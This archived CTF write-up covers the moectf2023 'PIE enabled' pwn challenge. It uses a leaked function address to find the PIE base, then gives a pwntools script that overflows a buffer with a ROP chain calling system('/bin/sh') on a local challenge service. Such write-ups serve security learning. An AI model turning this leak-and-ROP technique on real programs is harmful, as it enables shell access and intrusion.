---
title: moectf2023 - PIE enabled
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/24/pie_enabled
published_at: '2023-09-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:5da7fc018c1937a651330dad5242920d25fa105f763dc2279730c752d5173314
---

> **原文标题**：moectf2023 - PIE enabled
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/24/pie_enabled>
> **发布日期**：2023-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`pwn`, NX on, PIE on, Canary off, RELRO full
ghidra分析为64位程序

## 解题思路

vuln函数直接把自己的地址打印出来了...直接减一减拿到piebase就和之前的题一样了

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 46153)
sh.recvuntil(b'is:') # skip
elf = ELF('pwnpie')
vuln = elf.symbols['vuln']
pieBase = int(sh.recvline()[2:14], 16) - vuln # 做完才发现int可以直接从bytes转换，不一定是str
shstrAddr = pieBase + 0x4010
popRdiAddr = pieBase + 0x1323
systemAddr = pieBase + 0x11d8
sh.sendline(b'0'*0x58 + p64(popRdiAddr) + p64(shstrAddr) + p64(systemAddr))
sh.interactive()
```

Done.
